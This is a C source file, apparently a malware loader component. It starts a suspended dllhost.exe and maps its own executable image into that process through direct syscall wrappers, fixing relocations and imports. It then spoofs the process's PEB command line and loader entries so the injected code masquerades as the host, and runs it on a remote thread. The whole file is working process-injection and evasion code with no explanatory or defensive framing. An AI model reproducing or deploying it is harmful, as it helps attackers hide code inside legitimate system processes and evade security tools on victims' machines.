#include "sysc.h"
typedef struct { PVOID r1; PVOID peb; PVOID r2[2]; ULONG_PTR pid; PVOID r3; } PBI;
typedef struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } US;
static DWORD _prot(DWORD c){ if(c & IMAGE_SCN_MEM_EXECUTE) return (c & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ; if(c & IMAGE_SCN_MEM_WRITE) return PAGE_READWRITE; return PAGE_READONLY; }
int _is_injected(void) {
    BYTE* b=(BYTE*)GetModuleHandleW(0);
    if(!b) return 0;
    IMAGE_DOS_HEADER* d=(IMAGE_DOS_HEADER*)b;
    if(d->e_magic!=IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS* n=(IMAGE_NT_HEADERS*)(b+d->e_lfanew);
    BYTE* e=b+n->OptionalHeader.SizeOfImage;
    BYTE* s=(BYTE*)&_is_injected;
    return (s>=b && s<e);
}
int _inject_self(void) {
    BYTE* img; IMAGE_DOS_HEADER* dos; IMAGE_NT_HEADERS* nt; IMAGE_OPTIONAL_HEADER* oh; IMAGE_FILE_HEADER* fh; IMAGE_SECTION_HEADER* sc;
    DWORD soh, soi, ftr, otr, c, k; ULONGLONG pref, dl; IMAGE_DATA_DIRECTORY rd, id;
    WCHAR host[MAX_PATH], self[MAX_PATH], line[1024], wn[260]; UINT hn; STARTUPINFOW si; PROCESS_INFORMATION pi;
    PVOID base, rb, a; SIZE_T sz, wr, rz, s, lb; LONG st; ULONG o, pc;
    BYTE *b0, *e0, *peb, *pp, *ldr, *fl, *en2; IMAGE_BASE_RELOCATION* br; WORD* en; WORD i, t; ULONG_PTR* p; ULONG_PTR v;
    IMAGE_IMPORT_DESCRIPTOR* ds; HMODULE hm; ULONG_PTR *ft, *ot; FARPROC fn; PBI pbi; US us; HANDLE th;
    img=(BYTE*)GetModuleHandleW(0);
    if(!img) return 0;
    dos=(IMAGE_DOS_HEADER*)img;
    if(dos->e_magic!=IMAGE_DOS_SIGNATURE) return 0;
    nt=(IMAGE_NT_HEADERS*)(img+dos->e_lfanew);
    if(nt->Signature!=IMAGE_NT_SIGNATURE) return 0;
    oh=&nt->OptionalHeader;
    if(oh->Magic!=IMAGE_NT_OPTIONAL_HDR64_MAGIC) return 0;
    fh=&nt->FileHeader; soh=oh->SizeOfHeaders; soi=oh->SizeOfImage; pref=oh->ImageBase;
    rd=oh->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC]; id=oh->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    sc=IMAGE_FIRST_SECTION(nt);
    hn=GetSystemDirectoryW(host,MAX_PATH);
    if(!hn || hn>MAX_PATH-16) return 0;
    lstrcatW(host,L"\\dllhost.exe");
    ZeroMemory(&si,sizeof(si)); si.cb=sizeof(si);
    if(!CreateProcessW(host,0,0,0,0,CREATE_SUSPENDED,0,0,&si,&pi)) return 0;
    base=(PVOID)pref; sz=soi; wr=0;
    st=pNtAllocateVirtualMemory(pi.hProcess,&base,0,&sz,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE);
    if(st<0){ base=0; sz=soi; st=pNtAllocateVirtualMemory(pi.hProcess,&base,0,&sz,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE); }
    if(st<0 || !base) goto fail;
    pNtWriteVirtualMemory(pi.hProcess,base,img,soh,&wr);
    for(i=0;i<fh->NumberOfSections;i++){ if(sc[i].SizeOfRawData) pNtWriteVirtualMemory(pi.hProcess,(BYTE*)base+sc[i].VirtualAddress,img+sc[i].PointerToRawData,sc[i].SizeOfRawData,&wr); }
    dl=(ULONGLONG)base-pref;
    if(dl && rd.Size){ b0=img+rd.VirtualAddress; e0=b0+rd.Size;
        while(b0<e0){ br=(IMAGE_BASE_RELOCATION*)b0; if(!br->SizeOfBlock) break; c=(br->SizeOfBlock-8)/2; en=(WORD*)(b0+8);
            for(k=0;k<c;k++){ t=en[k]; if((t>>12)==IMAGE_REL_BASED_DIR64){ p=(ULONG_PTR*)((BYTE*)base+br->VirtualAddress+(t&0xFFF)); v=0; pNtReadVirtualMemory(pi.hProcess,p,&v,8,&wr); v=(ULONG_PTR)(v+dl); pNtWriteVirtualMemory(pi.hProcess,p,&v,8,&wr); } }
            b0+=br->SizeOfBlock; } }
    if(id.Size){ ds=(IMAGE_IMPORT_DESCRIPTOR*)(img+id.VirtualAddress);
        for(; ds->Name; ds++){ MultiByteToWideChar(CP_ACP,0,(char*)(img+ds->Name),-1,wn,260); hm=LoadLibraryW(wn); if(!hm) continue;
            ftr=(DWORD)((BYTE*)ds->FirstThunk-img); otr=ds->OriginalFirstThunk?(DWORD)((BYTE*)ds->OriginalFirstThunk-img):ftr;
            ft=(ULONG_PTR*)((BYTE*)base+ftr); ot=(ULONG_PTR*)(img+otr);
            for(; *ot; ot++,ft++){ if(IMAGE_SNAP_BY_ORDINAL(*ot)) fn=GetProcAddress(hm,(LPCSTR)(*ot&0xFFFF)); else fn=GetProcAddress(hm,(LPCSTR)(img+(*ot)+2)); pNtWriteVirtualMemory(pi.hProcess,ft,&fn,sizeof(fn),&wr); } } }
    for(i=0;i<fh->NumberOfSections;i++){ c=sc[i].Characteristics; if(!(c & IMAGE_SCN_MEM_DISCARDABLE)){ a=(BYTE*)base+sc[i].VirtualAddress; s=sc[i].Misc.VirtualSize?sc[i].Misc.VirtualSize:sc[i].SizeOfRawData; o=0; pNtProtectVirtualMemory(pi.hProcess,&a,&s,_prot(c),&o); } }
    a=base; s=soh; o=0; pNtProtectVirtualMemory(pi.hProcess,&a,&s,PAGE_READONLY,&o);
    if(pNtQueryInformationProcess(pi.hProcess,0,&pbi,sizeof(pbi),0)<0) goto fail;
    peb=(BYTE*)pbi.peb; if(!peb) goto fail;
    pp=0; if(pNtReadVirtualMemory(pi.hProcess,peb+0x20,&pp,8,&wr)<0 || !pp) goto fail;
    if(!GetModuleFileNameW(0,self,MAX_PATH)) goto fail;
    lstrcpyW(line,self); lstrcatW(line,L" -Stage run -kobx"); { const WCHAR* q = GetCommandLineW(); if (q && q[0] == 34) { q++; while (*q && *q != 34) q++; if (*q) q++; } else { while (*q && *q != 32) q++; } while (*q == 32) q++; if (*q) { lstrcatW(line, L" "); lstrcatW(line, q); } }
    lb=(lstrlenW(line)+1)*2; rb=0; rz=lb;
    if(pNtAllocateVirtualMemory(pi.hProcess,&rb,0,&rz,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE)<0) goto fail;
    pNtWriteVirtualMemory(pi.hProcess,rb,line,lb,&wr);
    us.Length=(USHORT)(lb-2); us.MaximumLength=(USHORT)lb; us.Buffer=(PWSTR)rb;
    pNtWriteVirtualMemory(pi.hProcess,pp+0x60,&us,sizeof(us),&wr);
    pNtWriteVirtualMemory(pi.hProcess,pp+0x70,&us,sizeof(us),&wr);
    ldr=0; if(pNtReadVirtualMemory(pi.hProcess,peb+0x18,&ldr,8,&wr)>=0 && ldr){ fl=0; if(pNtReadVirtualMemory(pi.hProcess,ldr+0x10,&fl,8,&wr)>=0 && fl){ en2=fl-0x10; pNtWriteVirtualMemory(pi.hProcess,en2+0x48,&us,sizeof(us),&wr); pNtWriteVirtualMemory(pi.hProcess,en2+0x58,&us,sizeof(us),&wr); } }
    th=0;
    if(pNtCreateThreadEx(&th,0x1FFFFF,0,pi.hProcess,(BYTE*)base+oh->AddressOfEntryPoint,0,0,0,0,0,0)<0 || !th) goto fail;
    pc=0; /* host thread stays suspended: dllhost main would ExitProcess on us */
    pNtClose(th); pNtClose(pi.hThread); pNtClose(pi.hProcess);
    return 1;
fail:
    TerminateProcess(pi.hProcess,0); pNtClose(pi.hThread); pNtClose(pi.hProcess); return 0;
}
